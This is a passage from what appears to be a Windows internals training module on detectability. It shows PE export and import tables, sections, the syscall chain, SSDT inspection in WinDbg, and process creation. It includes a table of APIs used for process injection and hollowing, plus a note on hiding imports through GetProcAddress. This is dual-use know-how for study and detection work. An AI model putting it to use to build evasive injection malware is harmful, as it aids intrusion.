00007ffd`de9559d1  "AccessCheckByType"
```

However, there is a discrepancy. In `AddressOfFunctions`, the second function is [`AccessCheck`](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-accesscheck), while in `AddressOfNames`, it appears as the first. There is an index `gap` that must be adjusted. This is where `AddressOfNameOrdinals` comes into play.

`AddressOfNameOrdinals` points to an array of 16-bit values, each representing the ordinal linked to a function name in the `AddressOfNames` array. This mapping allows the loader to find the correct index in the `AddressOfFunctions` array, which holds the actual addresses of the exported functions. `AddressOfNameOrdinals` connects function names to their corresponding ordinals.

```shell
0:001> dw 00007ffc`a4ed0000+0x2a4a98
00007ffc`a5174a98  0001 0002 0003 0004 0005 0006 0007 0008
00007ffc`a5174aa8  0009 000a 000b 000c 000d 000e 000f 0010
00007ffc`a5174ab8  0011 0012 0013 0014 0015 0016 0017 0018
00007ffc`a5174ac8  0019 001a 001b 001c 001d 001e 001f 0020
00007ffc`a5174ad8  0021 0022 0023 0024 0025 0026 0027 0028
00007ffc`a5174ae8  0029 002a 002b 002c 002d 002e 002f 0030
00007ffc`a5174af8  0031 0032 0033 0034 0035 0036 0037 0038
00007ffc`a5174b08  0039 003a 003b 003c 003d 003e 003f 0040

```

This array does not provide the actual function RVAs but gives indexes instead. 

The `i`-th export name maps to `AddressOfFunctions[ordinalOffsets[i]]`: The 0th export name corresponds to the function at `AddressOfFunctions[1]`, the 1st export name maps to `AddressOfFunctions[2]`, and so on.

```shell
Index 0 = 0x0001 -> Export 0 is AccessCheck
Index 1 = 0x0002 -> Export 1 is AccessCheckAndAuditAlarmW
Index 2 = 0x0003 -> Export 2 is AccessCheckByType
...
```

In WinDbg, the [!dh](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-dh) command with the `-e` option allows us to display all the exports of a module.

```shell
0:020> !dh -e kernelbase

_IMAGE_EXPORT_DIRECTORY 00007ffdde950ec0 (size: 0000ef4c)
Name: KERNELBASE.dll 
Characteristics: 00000000 Ordinal base: 1.
Number of Functions: 1910. Number of names: 1910. EAT: 00007ffdde950ee8.
   ordinal hint target           name
         2    0 00007FFDDE71DA80 AccessCheck
         3    1 00007FFDDE721AC0 AccessCheckAndAuditAlarmW
         4    2 00007FFDDE71D9D0 AccessCheckByType
         5    3 00007FFDDE7D0BD0 AccessCheckByTypeAndAuditAlarmW
         6    4 00007FFDDE7D0D10 AccessCheckByTypeResultList
         7    5 00007FFDDE7D0DD0 AccessCheckByTypeResultListAndAuditAlarmByHandleW
         8    6 00007FFDDE7D0F70 AccessCheckByTypeResultListAndAuditAlarmW
         9    7          AcquireSRWLockExclusive (forwarded to NTDLL.RtlAcquireSRWLockExclusive)
        10    8          AcquireSRWLockShared (forwarded to NTDLL.RtlAcquireSRWLockShared)
        11    9 00007FFDDE73DA40 AcquireStateLock
        12   10 00007FFDDE729620 ActivateActCtx
		<SNIP>
```

Later, we will explore how to hook a module's export table to redirect any imported function to our own function within a custom-injected DLL for detection purposes.

---

#### Import Address Table (IAT)

A module's import table is located using the `Data Directory` at index `1`. In this case, the RVA at `OptionalHeader.DataDirectory[1].VirtualAddress` is `0x2afe0c,` which points to the Import Table, an array of `IMAGE_IMPORT_DESCRIPTOR` structures.

```shell
0:020> dt ntdll!_IMAGE_NT_HEADERS64 00007ffd`de6b0000+0n256 

OptionalHeader.DataDirectory[1].VirtualAddress
   +0x018 OptionalHeader                                 : 
      +0x070 DataDirectory                                  : [1] 
         +0x000 VirtualAddress                                 : 0x2afe0c
```

Adding this RVA to the module's base address (kernelbase in this case) gives the address of the import table which consists of structures of type `IMAGE_IMPORT_DESCRIPTOR`.

```shell
0:020> dt _IMAGE_IMPORT_DESCRIPTOR 00007ffd`de6b0000+0x2afe0c

combase!_IMAGE_IMPORT_DESCRIPTOR
   +0x000 Characteristics     : 0x2afec0
   +0x000 OriginalFirstThunk  : 0x2afec0
   +0x004 TimeDateStamp       : 0
   +0x008 ForwarderChain      : 0
   +0x00c Name                : 0x2b2792
   +0x010 FirstThunk          : 0x1e4478
```

This is the first entry of the import table and it represents a `single imported DLL`. 

* `OriginalFirstThunk` is an RVA to the **Import Name Table (INT)** which lists the names of the imported functions
* `Name` is an RVA to the string **name** of this imported DLL
* `FirstThunk` is an RVA to the actual **Import Address Table (IAT)** which is populated with the actual function addresses during module loading

To retrieve the DLL name, we dereference the address specified in the `Name` field:

```shell
0:020> da 00007ffd`de6b0000+0x2b2792
00007ffd`de962792  "ntdll.dll"
```

This confirms that the first import descriptor refers to `ntdll.dll`. The corresponding `Import Name Table (INT)`, pointed to by `OriginalFirstThunk`, contains references to structures describing each imported function:

```shell
0:020> dd 00007ffd`de6b0000+0x2afec0

00007ffd`de95fec0  002b16c8 00000000 002b16e0 00000000
00007ffd`de95fed0  002b16f4 00000000 002b1714 00000000
...
```

Each non-zero value is an RVA to an `IMAGE_IMPORT_BY_NAME` structure, defined as follows:

```cpp
typedef struct _IMAGE_IMPORT_BY_NAME {
    USHORT Hint;
    CHAR   Name[1];
} IMAGE_IMPORT_BY_NAME, *PIMAGE_IMPORT_BY_NAME;
```

The function name is located directly after the 2-byte `Hint` field. By adding `2` to the address, we can access the function name string.

```shell
0:020> da 00007ffd`de6b0000+002b1930+2
00007ffd`de961932  "RtlUpcaseUnicodeChar"

0:020> da 00007ffd`de6b0000+002b173c+2
00007ffd`de96173e  "RtlSubAuthoritySid"

0:020> da 00007ffd`de6b0000+002b1868+2
00007ffd`de96186a  "SbSelectProcedure"
```

To inspect the `Import Address Table (IAT)`, we dump the memory at the address pointed to by `FirstThunk`:

```shell
0:015> dd 00007ffc`a4ed0000+0x1e4478
00007ffc`a50b4478  a75bc7e0 00007ffc a7546760 00007ffc
...

0:015> dqs 00007ffc`a4ed0000+0x1e4478
00007ffc`a50b4478  00007ffc`a75bc7e0 ntdll!_C_specific_handler
00007ffc`a50b4480  00007ffc`a7546760 ntdll!RtlFreeAnsiString
...
```

Each entry here is a pointer to the actual function in the imported DLL, resolved by the loader.

To list all DLLs imported by `kernelbase.dll`, we use the following WinDbg loop to scan the import table. Each `_IMAGE_IMPORT_DESCRIPTOR` is `0x14` bytes. The loop terminates when the `Name` field is zero:

```shell
0:020> .for (r $t0 = 0; @$t0 < 0x100; r $t0 = @$t0 + 0x14) { .if (poi(0x00007ffdde6b0000 + 0x2afe0c + @$t0 + 0xc) != 0) { .printf "Entry %d: ", @$t0 / 0x14; dt _IMAGE_IMPORT_DESCRIPTOR 0x00007ffdde6b0000 + 0x2afe0c + @$t0 Name } .else { .printf "End of Import Table\n"; .break } }

Entry 0: combase!_IMAGE_IMPORT_DESCRIPTOR
   +0x00c Name : 0x2b2792
Entry 1: combase!_IMAGE_IMPORT_DESCRIPTOR
   +0x00c Name : 0x2b2b2c
Entry 2: combase!_IMAGE_IMPORT_DESCRIPTOR
   +0x00c Name : 0x2b5782
Entry 3: combase!_IMAGE_IMPORT_DESCRIPTOR
   +0x00c Name : 0x2b57a6
End of Import Table
```

Finally, we display the name of each imported DLL:

```shell
0:020> da 0x00007ffdde6b0000+0x2b2792
00007ffd`de962792  "ntdll.dll"

0:020> da 0x00007ffdde6b0000+0x2b2b2c
00007ffd`de962b2c  "api-ms-win-eventing-provider-l1-"
00007ffd`de962b4c  "1-0.dll"

0:020> da 0x00007ffdde6b0000+0x2b5782
00007ffd`de965782  "api-ms-win-core-apiquery-l1-1-0."
00007ffd`de9657a2  "dll"

0:020> da 0x00007ffdde6b0000+0x2b57a6
00007ffd`de9657a6  "api-ms-win-core-apiquery-l1-1-1."
00007ffd`de9657c6  "dll"
```

This shows that `kernelbase.dll` imports functions from several modules, including `ntdll.dll` and various API sets. These same DLLs are found when loading the DLL in `PE-bear` and examining the imports section:

![PE-bear interface displaying "KernelBase.dll" structure. Left panel shows headers and sections like .text and .data. Right panel lists imported DLLs, including "ntdll.dll" and others, with details like function count and offsets.](images/module-311-012.png)

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Apart from <code>ntdll.dll</code>, the other DLLs loaded by <code>kernelbase.dll</code> are not actual DLLs but <a href="https://learn.microsoft.com/en-us/windows/win32/apiindex/windows-apisets">API sets</a>, identifiable by the <code>api-ms</code> prefix. The purpose of an API set is to provide an architectural separation from the <code>host DLL</code> in which a given Win32 API/service is implemented and the functional contract to which the API belongs.</p>
    </div>
</div>

We can also display the module's imports using the `!dh` command along with the `-i` parameter, which handles parsing the import table for us:

```shell
0:020> !dh -i kernelbase

	<SNIP>

  _IMAGE_IMPORT_DESCRIPTOR 00007ffdde95fe0c
    ntdll.dll
      00007FFDDE894478 Import Address Table
      00007FFDDE95FEC0 Import Name Table
                     0 time date stamp
                     0 Index of first forwarder reference

       00007FFDE105C7E0  8C7 __C_specific_handler
       00007FFDE0FE6760  3F5 RtlFreeAnsiString
       00007FFDE0FE9580  2DA RtlAnsiStringToUnicodeString
       00007FFDE10100B0  487 RtlInitializeSid
       00007FFDE113D740   BC NlsMbCodePageTag
       00007FFDE1041600  5D3 RtlSubAuthoritySid
       00007FFDE0FE6B80  39A RtlDosPathNameToRelativeNtPathName_U
       00007FFDE0FE6760  3FE RtlFreeUnicodeString
       00007FFDE100BA40  471 RtlInitUnicodeString
       00007FFDE10485B0  436 RtlGetOwnerSecurityDescriptor
       00007FFDE0FEA320  565 RtlReleaseRelativeName
       00007FFDE104A0C0  4D2 RtlLengthRequiredSid
       00007FFDE1031310  5F7 RtlUnicodeStringToAnsiString
       00007FFDE0FE52F0  464 RtlInitAnsiString
       00007FFDE1059F00   9C LdrResRelease
	  
	  <SNIP>
	   
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">A program can hide certain functions from its import table by choosing not to declare them statically. Instead, it can resolve them dynamically at runtime using an API like <a href="https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress">GetProcAddress</a>. This API allows resolving the name of a function exported by a specific module into an address. It also enables obtaining pointers to exported but undocumented functions.
</p>
    </div>
</div>

---

## Sections

In a PE file, a section is a distinct area defined in the section table that contains specific types of data, such as executable code, initialized data, or resources. Each section has a header described by an [`IMAGE_SECTION_HEADER`](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-image_section_header) structure, which includes metadata like its name, size, and memory address. Sections organize various types of data and code within the executable, including code, initialized data, uninitialized data, resources, and import or export tables. Each section has specific attributes that control how it is loaded into memory and accessed during execution.

In WinDbg, we can view all the sections of a running process image using the `!dh` command with the `-s` option, as shown here with `powershell.exe`. Each entry provides, among other details, the section's name, its size, and its relative virtual address (RVA).

```shell
0:020> !dh -s powershell

SECTION HEADER #1
   .text name
   10895 virtual size
    1000 virtual address
   10A00 size of raw data
     400 file pointer to raw data
   <SNIP>

SECTION HEADER #2
  .rdata name
    CFC2 virtual size
   12000 virtual address
    D000 size of raw data
   10E00 file pointer to raw data
   <SNIP>

SECTION HEADER #3
   .data name
    1394 virtual size
   1F000 virtual address
     800 size of raw data
   1DE00 file pointer to raw data
   <SNIP>

SECTION HEADER #4
  .pdata name
    11A0 virtual size
   21000 virtual address
    1200 size of raw data
   1E600 file pointer to raw data
   <SNIP>

SECTION HEADER #5
   .rsrc name
   57D88 virtual size
   23000 virtual address
   57E00 size of raw data
   1F800 file pointer to raw data
   <SNIP>

SECTION HEADER #6
  .reloc name
     ABC virtual size
   7B000 virtual address
     C00 size of raw data
   77600 file pointer to raw data
   <SNIP>
```

The purpose of each section is [documented by Microsoft](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format#general-concepts). The following table lists each PE section that we may encounter within a PE image, along with the type of data it holds and its intended function.

| Section Header | Description                                                                                                                                                  |
|----------------|--------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `.text`        | Contains the `executable code` of the program. This is the only section that should include code and can carry out execution. |
| `.rdata`       | Holds read-only initialized data, such as literal strings, constants, and debug directory information. |
| `.data`        | Stores initialized global and static variables that are accessible throughout the program. |
| `.pdata`       | Contains exception handling and unwind information, supporting structured exception handling (SEH). |
| `.rsrc`        | Houses resources used by the program, including icons, bitmaps, and other embedded files. |
| `.reloc`       | Contains relocation information, allowing the program to be loaded at different memory addresses. |
| `.bss`         | Contains uninitialized data, typically global and static variables that are zero-initialized at runtime. |
| `.edata`       | Holds the export table, listing functions and data exported by the module.                    |
| `.idata`       | Contains the import table, detailing functions and data imported from other modules.          |
| `.tls`         | Stores Thread Local Storage data, which is unique for each thread in the process.             |
| `.debug`       | Includes debugging information used by debuggers and development tools.                       |
| `.stab`        | Used for symbol table information, primarily in older or specific debugging formats.          |
| `.sxdata`      | Supports structured exception handling (SEH) by listing exception registration data.          |
| `.bound_import`| Contains information about statically bound imports to speed up the loading process.          |
| `.loadcfg`     | Holds load configuration data, including security features like SafeSEH and DEP settings.     |
| `.crt`         | Contains C runtime initialization and termination routines, such as constructors and destructors. |
| `.rsrc$01`     | A subsection of `.rsrc`, potentially used for specific resource types like icons or menus.    |
| `.reloc$A`     | A subsection of `.reloc`, used for specific relocation information.                           |
| `.mrdata`      | Stores managed read-only data, typically used in .NET assemblies to hold metadata and other read-only information. |                 |


# The Win32 API/Call Chain

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **SwishDbgExt.dll**: `C:\Low-Level-Detectability\Tools\SwishDbgExt\Release\x64\SwishDbgExt.dll`

---

The functions provided by the Win32 API, such as [`CreateFile`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilea), [`ReadFile`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-readfile), [`MessageBox`](https://learn.microsoft.com/en-us/windows/win32/api/winuser/nf-winuser-messagebox), [`ShellExecute`](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-winexec), and so on, are standard interfaces for Windows application developers. They originate from Dynamic-Link Libraries such as `user32.dll`, `shell32.dll`, or `ws2_32.dll`.

These functions, for instance, facilitate interaction between applications and the operating system by providing developers with features such as `file creation`, `data reading and writing`, `dialog box display`, and `program execution`. They act as wrappers around `system calls`, enabling applications to access system functionalities while hiding the underlying complexity. Internally, these functions trigger appropriate system calls so that the kernel can handle necessary operations, such as memory allocation and management, I/O operations, and thread management.

The following table showcases some commonly used Win32 API functions and their purpose. These APIs are often used for malware development purposes:

| API(s)                                               | Purpose                                                                 |
|------------------------------------------------------|-------------------------------------------------------------------------|
| `CreateProcessA` / `CreateProcessW`                  | Starts a new process.                                                  |
| `ShellExecuteExA` / `ShellExecuteExW`                | Executes programs with extended options (e.g., "runas").               |
| `LoadLibraryA` / `LoadLibraryW`                      | Loads a DLL into the calling process.                                  |
| `GetProcAddress`                                     | Gets function address from a loaded DLL.                               |
| `VirtualAlloc` / `VirtualAllocEx`                    | Allocates memory in local or remote process.                           |
| `VirtualProtect` / `VirtualProtectEx`                | Changes memory protection (e.g., to RWX).                              |
| `WriteProcessMemory`                                 | Writes to memory of another process (e.g., for injection).             |
| `ReadProcessMemory`                                  | Reads memory from another process.                                     |
| `CreateRemoteThread` / `CreateRemoteThreadEx`        | Creates a thread in a remote process (classic injection method).       |
| `QueueUserAPC`                                       | Injects code via queued APC (less detectable).                         |
| `SetThreadContext` / `GetThreadContext`              | Alters thread execution (used in process hollowing, etc).              |
| `ResumeThread` / `SuspendThread`                     | Controls execution of threads (used in process hollowing, injection).  |
| `OpenProcess`                                        | Gets handle to a process with desired access.                          |
| `OpenThread`                                         | Gets handle to a thread.                                               |
| `OpenProcessToken` / `AdjustTokenPrivileges`         | Elevates privileges (e.g., `SeDebugPrivilege`).                        |
| `LookupPrivilegeValueA` / `LookupPrivilegeValueW`    | Resolves privilege name to LUID for adjustment.                        |
| `CreateToolhelp32Snapshot`                           | Enumerates processes, threads, and modules.                            |
| `Process32First` / `Process32Next`                   | Lists running processes.                                               |
| `Thread32First` / `Thread32Next`                     | Lists threads in the system.                                           |
| `Module32First` / `Module32Next`                     | Lists loaded modules in a process.                                     |
| `CreateFileA` / `CreateFileW`                        | Opens or creates files, devices, or named pipes.                       |
| `ReadFile` / `WriteFile`                             | Reads from or writes to a file or I/O device.                          |
| `CreateNamedPipeA` / `CreateNamedPipeW`              | Creates named pipe for IPC.                                            |
| `ConnectNamedPipe`                                   | Waits for client to connect to named pipe.                             |
| `CreatePipe`                                         | Creates anonymous pipes for IPC.                                       |
| `PeekNamedPipe`                                      | Inspects data in pipe without removing it.                             |
| `DeleteFileA` / `DeleteFileW`                        | Deletes a file (used to remove payloads or clean up).                  |
| `MoveFileExA` / `MoveFileExW`                        | Moves or renames a file (used for staging or cleanup).                 |
| `CreateMutexA` / `CreateMutexW`                      | Creates a mutex object (often used for singleton checks).              |
| `CreateEventA` / `CreateEventW`                      | Creates an event object (used for sync or signaling).                  |
| `WaitForSingleObject`                                | Waits for a thread or handle to signal (used in coordination).         |
| `TerminateProcess`                                   | Forcefully terminates a process.                                       |
| `ExitProcess` / `ExitThread`                         | Ends a process or thread cleanly.                                      |


This high level of abstraction allows developers to focus on their applications' logic without worrying about system-specific implementation details.

These functions are part of, or rely on, libraries that are lower in abstraction. Three dynamic-link libraries are crucial for the operation of any Windows application: `Kernel32.dll`, `Kernelbase.dll`, and `Ntdll.dll`. As we've seen earlier, these are the first three DLLs that are loaded by the Windows Loader during any process startup.

- `Kernel32.dll` is the highest of the three in terms of abstraction. It provides applications with interfaces that can be directly used by developers, such as functions for file management, process management, and memory management.

- `Kernelbase.dll` is lower in abstraction. It was introduced to address `performance` and `compatibility` issues between different versions of Windows. It provides additional functions compared to Kernel32.dll, and various functions in `Kernel32.dll` redirect to functions in `Kernelbase.dll`.

- `Ntdll.dll` is the lowest level of abstraction and the last step before the transition to the kernel. This DLL provides system call functions, among other functions. A system call function contains a `syscall` instruction, which triggers the switch to the kernel, which then processes the request. System call functions are invoked by higher-level abstraction DLLs that act as wrappers around them. The functions exported by `ntdll.dll` are not intended to be used by developers but only by higher-level DLLs.

The following diagram illustrates an example flow of function calls when a user-mode program executes functions like `VirtualAllocEx` and `CreateProcessA`. Starting from `Program.exe`, threads invoke these functions through `kernel32.dll`, which forwards the calls to `kernelbase.dll`, and then to `ntdll.dll`.
Afterwards, `ntdll.dll` transitions into kernel mode by calling the native system routines (also known as system services) `NtAllocateVirtualMemory` and `NtCreateUserProcess`, which are contained within the Windows kernel (NTOS). This highlights the layered structure of Windows API calls from user space to kernel space.

![Flowchart showing a user-level process "Program.exe" with threads calling functions like VirtualAllocEx and CreateProcessA. These interact with KERNEL32.dll, KERNELBASE.dll, and NTDLL.dll, leading to kernel-level functions NtAllocateVirtualMemory and NtCreateUserProcess in NTOS.](images/module-311-013.png)

Let's take a closer look at what the implementation of `VirtualAlloc` looks like in `kernel32.dll`.

If we examine the exports of `kernel32.dll`, we'll notice that the address of the exported function `VirtualAlloc` actually points to `VirtualAllocStub`.

```shell
0:018> !dh -e kernel32
<SNIP>
      1498 1497 00007FFCA61A8C90 VirtualAlloc
	  
0:018> ln 00007FFCA61A8C90
Browse module
Set bu breakpoint

(00007ffc`a61a8c90)   KERNEL32!VirtualAllocStub
```

Let's unassemble the `VirtualAllocStub` using the [u](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/u--unassemble-) command: 

```shell
0:018> u KERNEL32!VirtualAllocStub L1

KERNEL32!VirtualAllocStub:
00007fff`960e3bf0 48ff2551110700  jmp     qword ptr [KERNEL32!_imp_VirtualAlloc (00007fff`96154d48)]
```

It contains only an unconditional jump to the address pointed to by `KERNEL32!_imp_VirtualAlloc`. Let's resolve this address using `poi()`:

```shell
0:018> ? poi(KERNEL32!_imp_VirtualAlloc)
Evaluate expression: 140735688810224 = 00007fff`94bd1ef0
```

The pointer points to the address `00007fff94bd1ef0`, which turns out to be the `VirtualAlloc` address within `kernelbase.dll`:

```shell
0:018> u 00007fff`94bd1ef0

KERNELBASE!VirtualAlloc:
00007fff`94bd1ef0 4883ec38        sub     rsp,38h
00007fff`94bd1ef4 4889542448      mov     qword ptr [rsp+48h],rdx
00007fff`94bd1ef9 48894c2440      mov     qword ptr [rsp+40h],rcx
00007fff`94bd1efe 4885c9          test    rcx,rcx
00007fff`94bd1f01 740f            je      KERNELBASE!VirtualAlloc+0x22 (00007fff`94bd1f12)
00007fff`94bd1f03 8b050f602f00    mov     eax,dword ptr [KERNELBASE!SysInfo+0x18 (00007fff`94ec7f18)]
00007fff`94bd1f09 483bc8          cmp     rcx,rax
00007fff`94bd1f0c 0f8296ce0800    jb      KERNELBASE!VirtualAlloc+0x8ceb8 (00007fff`94c5eda8)
```

We can clearly see that there is indeed a redirection of certain functions from `kernel32.dll` to their implementation in `Kernelbase.dll`. Now, let's explore why these are considered wrappers around Ntdll's system calls.

If we reverse engineer the `VirtualAlloc` function within `KernelBase.dll`, we notice that it invokes the system call function `NtAllocateVirtualMemory` through a branch that passes the corresponding values to the registers `r9`, `r8`, `rdx`, and `rcx`. These values are then transmitted to the frame of the `NtAllocateVirtualMemory` function in the calling thread's call stack:

![Disassembly code flowchart showing function calls and operations. Includes VirtualAlloc function with arguments, conditional jumps, and a call to NtAllocateVirtualMemory. Arrows indicate code execution paths.](images/module-311-015.png)

A similar observation can be made when reversing `VirtualProtectEx` in `KernelBase.dll`, as it calls the native function `NtProtectVirtualMemory` to delegate the memory protection change request to the kernel.

![Disassembly code for VirtualProtectEx function with arguments like hProcess and lpAddress. Includes a call to NtProtectVirtualMemory, with operations and conditional jump.](images/module-311-014.png)

There can be multiple branches before reaching a system call function within `ntdll.dll`, depending on the functions and operations being performed. However, they always eventually either directly invoke a syscall function or indirectly invoke it by calling other functions.

A system call function in `ntdll.dll` is typically prefixed with either `Nt` or `Zw`. In user-mode, there is no distinction between the two: for example, `ZwWriteFile` and `NtWriteFile` point to the same address and share the exact same instruction sequence.

This sequence of operations is known as the syscall stub, and it is identical for each system call except for one detail: the `syscall ID`, which varies among them.

The syscall ID, also known as the `System Service Number` (`SSN`), is different for each syscall function. This value is crucial, as it identifies the routine that will be executed by the kernel once the switch to kernel mode is made, i.e., once the syscall instruction is executed. The syscall ID is stored in the `EAX` register (the low part of `RAX`). When execution passes to the kernel, it performs a series of operations where it reads this identifier and then locates the corresponding routine within a kernel-mode structure called the System [System Service Dispatch Table (SSDT)](https://en.wikipedia.org/wiki/System_Service_Descriptor_Table). The SSDT is contained within the Windows kernel (`ntoskrnl.exe`).

The syscall ID is equal to `0x4E` within `NtCreateThread`'s syscall stub: 

```shell
0:036> u ntdll!NtCreateThread
ntdll!NtCreateThread:
00007fff`8530fd20 4c8bd1          mov     r10,rcx
00007fff`8530fd23 b84e000000      mov     eax,4Eh  <---
00007fff`8530fd28 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007fff`8530fd30 7503            jne     ntdll!NtCreateThread+0x15 (00007fff`8530fd35)
00007fff`8530fd32 0f05            syscall
00007fff`8530fd34 c3              ret
00007fff`8530fd35 cd2e            int     2Eh
00007fff`8530fd37 c3              ret
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">In WinDbg, the <code>h</code> that follows a value indicates that the value is in its hexadecimal form.</p>
    </div>
</div>

The syscall ID is equal to `0x18` within the `NtAllocateVirtualMemory`'s syscall stub: 

```shell
0:025> u NtAllocateVirtualMemory
ntdll!NtAllocateVirtualMemory:
00007ffe`cb0ef660 4c8bd1          mov     r10,rcx
00007ffe`cb0ef663 b818000000      mov     eax,18h  <---
00007ffe`cb0ef668 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ffe`cb0ef670 7503            jne     ntdll!NtAllocateVirtualMemory+0x15 (00007ffe`cb0ef675)
00007ffe`cb0ef672 0f05            syscall
00007ffe`cb0ef674 c3              ret
00007ffe`cb0ef675 cd2e            int     2Eh
00007ffe`cb0ef677 c3              ret
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The syscall IDs of native system functions vary depending on the Windows version. In this case, the illustrated syscall IDs are from Windows 10 22H2. The <a href="https://j00ru.vexillium.org/syscalls/nt/64/">following website</a> provides a comprehensive view of all system call IDs for the functions exported by <code>ntdll.dll</code>, covering every Windows version from Windows XP to Windows 11.
</p>
    </div>
</div>

Note that another native library, `win32u.dll`, also exports syscall functions. It provides an interface for GUI-related operations, and its functions typically begin with either `NtUser` or `NtGdi`. Here is an example:

```shell
0:018> u win32u!NtUserUnregisterHotKey
win32u!NtUserUnregisterHotKey:
00007fff`94fac700 4c8bd1          mov     r10,rcx
00007fff`94fac703 b893150000      mov     eax,1593h
00007fff`94fac708 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007fff`94fac710 7503            jne     win32u!NtUserUnregisterHotKey+0x15 (00007fff`94fac715)
00007fff`94fac712 0f05            syscall
```

---
## System Call Handling on the Kernel Side

Once the transition to kernel-mode occurs, the kernel retrieves the syscall ID from the `EAX` register and dispatches it to the corresponding kernel routine. The name of each kernel routine handling a system call matches exactly the name of the function exported by `ntdll.dll`.

The pointers to these routines are stored in a table called the `System Service Descriptor Table (SSDT)`. To display its contents more efficiently than by manually parsing the kernel functions it references, we will use the [`SwishDbgExt`](https://github.com/MagnetForensics/SwishDbgExt) plugin, which is provided as a DLL (`SwishDbgExt.dll`).

To do this, we start a local kernel debugging session and load the plugin in WinDbg using the `!load` command followed by the path to the plugin's DLL file.

```shell
lkd> !load C:\Low-Level-Detectability\Tools\SwishDbgExt\Release\x64\SwishDbgExt.dll
       SwishDbgExt 3.0.20180330.1 - Incident Response & Digital Forensics Debugging Extension
       SwishDbgExt Copyright (C) 2016 Comae Technologies FZE
       SwishDbgExt Copyright (C) 2014-2016 Matthieu Suiche (@msuiche) - http://msuiche.net

       This program comes with ABSOLUTELY NO WARRANTY; for details type `show w'.
       This is free software, and you are welcome to redistribute it
       under certain conditions; type `show c' for details.
```

The plugin offers several useful commands for kernel debugging tasks. We can view the full list of available commands in the [tool's GitHub repository](https://github.com/MagnetForensics/SwishDbgExt?tab=readme-ov-file#commands).

Once the plugin is loaded, we can use the `!ms_ssdt` command to display the contents of the System Service Descriptor Table, including the symbol and address associated with each of its entries.

```shell
lkd> !ms_ssdt
    |-------|--------------------|--------------------------------------------------------|---------|--------|
    | Index | Address            | Name                                                   | Patched | Hooked |
    |-------|--------------------|--------------------------------------------------------|---------|--------|
    |     0 | 0xFFFFF80345A2AB60 | nt!NtAccessCheck                                       |         |        |
    |     1 | 0xFFFFF80345B16370 | nt!NtWorkerFactoryWorkerReady                          |         |        |
    |     2 | 0xFFFFF80345ED9930 | nt!NtAcceptConnectPort                                 |         |        |
    |     3 | 0xFFFFF803460D97E0 | nt!NtMapUserPhysicalPagesScatter                       |         |        |
    |     4 | 0xFFFFF80345E11530 | nt!NtWaitForSingleObject                               |         |        |
    |     5 | 0xFFFFF80345C00370 | nt!NtCallbackReturn                                    |         |        |
    |     6 | 0xFFFFF80345DF9240 | nt!NtReadFile                                          |         |        |
	<SNIP>
```

Each time a system call function is invoked from user mode through `ntdll.dll`, it triggers a transition to kernel mode, where the corresponding kernel routine, bearing the exact same name, is executed. The kernel identifies the appropriate routine to dispatch by referencing the system call number stored in the `EAX` register.

![WinDbg interface showing a list of system service dispatch table (SSDT) entries with addresses and function names like NtAccessCheck and NtWaitForSingleObject. Disassembly window displays assembly instructions for selected functions.](images/module-311-016.png)


# Process/Thread Creation & Runtime Structures

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

---
## Process/Thread Creation

On Windows, the distinction between a process and a thread is more pronounced than on Linux. A process is an operating system object that `encapsulates` various resources required for its execution. Each process serves as a `container` for resources and provides the environment in which its threads execute code. A Windows process includes, among [other things](https://learn.microsoft.com/en-us/windows/win32/procthread/about-processes-and-threads):

- A unique identifier known as the process ID (PID)
- A private virtual memory address space
- Executable code loaded into the process's virtual address space, typically originating from the `.text` section of the executable
- A set of open handles to system resources
- A security context
- Environment variables
- At least one thread responsible for executing the program’s code

Strictly speaking, it is not the process itself that executes, but rather its threads. The first thread of the process runs its entry point, such as the main function. A thread can execute only one instruction at a time but can create additional threads, each with its own entry point defined during creation using functions like [CreateThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread) or [CreateRemoteThreadEx](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethreadex).

On Windows, the system call [`NtCreateUserProcess`](https://ntdoc.m417z.com/ntcreateuserprocess) handles process creation, while [`NtCreateThreadEx`](https://ntdoc.m417z.com/ntcreatethreadex) is responsible for creating threads.

The `NtCreateUserProcess` system call is called as a result of invoking one of the following Win32 API functions that handle process creation. Each function serves different use cases depending on the required security context and available privileges:

* [`CreateProcessA`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa) creates a process using the same security token as the calling process. It is the standard method for starting a new process without changing the security context.

* [`CreateProcessAsUser`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasusera) creates a process under the security context of another user by supplying a valid primary token. It requires the `SE_ASSIGNPRIMARYTOKEN_NAME` and `SE_INCREASE_QUOTA_NAME` privileges.

